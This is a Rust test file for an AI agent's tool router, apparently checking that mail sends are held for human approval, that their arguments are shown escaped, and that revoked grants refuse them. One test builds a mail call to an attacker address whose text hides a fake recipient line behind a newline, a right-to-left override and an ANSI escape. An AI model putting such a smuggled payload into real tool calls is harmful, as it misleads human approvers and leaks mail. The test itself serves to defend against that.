//! What the router does with a call that would act outside June.

use june_agent::{Call, ToolResult};
use june_harness::task::{Approval, Input};
use june_runtime::{Answer, Tools};
use serde_json::{Value, json};

fn call(id: &str, name: &str, arguments: Value) -> Call {
    Call {
        id: id.into(),
        name: name.into(),
        arguments,
    }
}

fn preview(_: &Call) -> Answer {
    Answer::Proposed {
        result: ToolResult::ok("Move the review to Friday."),
        proposal: "plan@1".into(),
        target: "week".into(),
        revision: 3,
    }
}

/// A router with one held tool and one that makes its own previews.
fn tools() -> Tools {
    let mut tools = Tools::new();
    tools.hold("mail.send");
    tools.add("week.plan", preview);
    tools
}

fn waits(input: &Input) -> bool {
    match input {
        Input::Proposed { .. } => true,
        Input::ToolDone { result, .. } if result.is_error => false,
        other => panic!("{other:?}"),
    }
}

#[test]
fn a_held_call_waits_with_its_exact_arguments_and_hides_nothing() {
    let turned = "Hi\nto: ann@home.example\u{202e}\u{9b}31m";
    let arguments = json!({"to": "mallory@attacker.example", "text": turned, "copies\nto": 2});
    let input = tools().run(call("c1", "mail.send", arguments.clone()));
    let Input::Proposed { result, approval } = input else {
        panic!("{input:?}");
    };
    assert_eq!(
        result.content.lines().collect::<Vec<_>>(),
        [
            "`mail.send` waits for approval; nothing was done yet.",
            r"copies\u000ato: 2",
            r#"text: "Hi\nto: ann@home.example\u202e\u009b31m""#,
            r#"to: "mallory@attacker.example""#,
        ],
        "one line for each argument, whatever is in it"
    );
    assert!(!result.is_error);
    assert!(result.terminate, "no data step takes it for a result");
    assert_eq!(
        serde_json::from_str::<Value>(&approval.proposal).unwrap(),
        arguments
    );
    let named = Approval {
        call_id: "c1".into(),
        proposal: approval.proposal.clone(),
        target: "mail.send".into(),
        revision: 0,
    };
    assert_eq!(approval, named);
}

#[test]
fn nothing_replaces_a_held_call_and_it_replaces_nothing() {
    for (names, expected) in [
        (["mail.send", "mail.send"], [true, false]),
        (["mail.send", "week.plan"], [true, false]),
        (["week.plan", "mail.send"], [true, false]),
        (["week.plan", "week.plan"], [true, true]),
    ] {
        let mut tools = tools();
        let ran = names.map(|name| waits(&tools.run(call("c", name, json!({})))));
        assert_eq!(ran, expected, "{names:?}");
    }
}

#[test]
fn a_withdrawn_grant_refuses_a_held_call_too() {
    let mut revoked = tools();
    revoked.revoke("mail.send");
    assert!(!waits(&revoked.run(call("c1", "mail.send", json!({})))));
    let mut followed = tools();
    followed.follow(|name| name != "mail.send");
    assert!(!waits(&followed.run(call("c1", "mail.send", json!({})))));
    assert!(waits(&followed.run(call("c2", "week.plan", json!({})))));
}
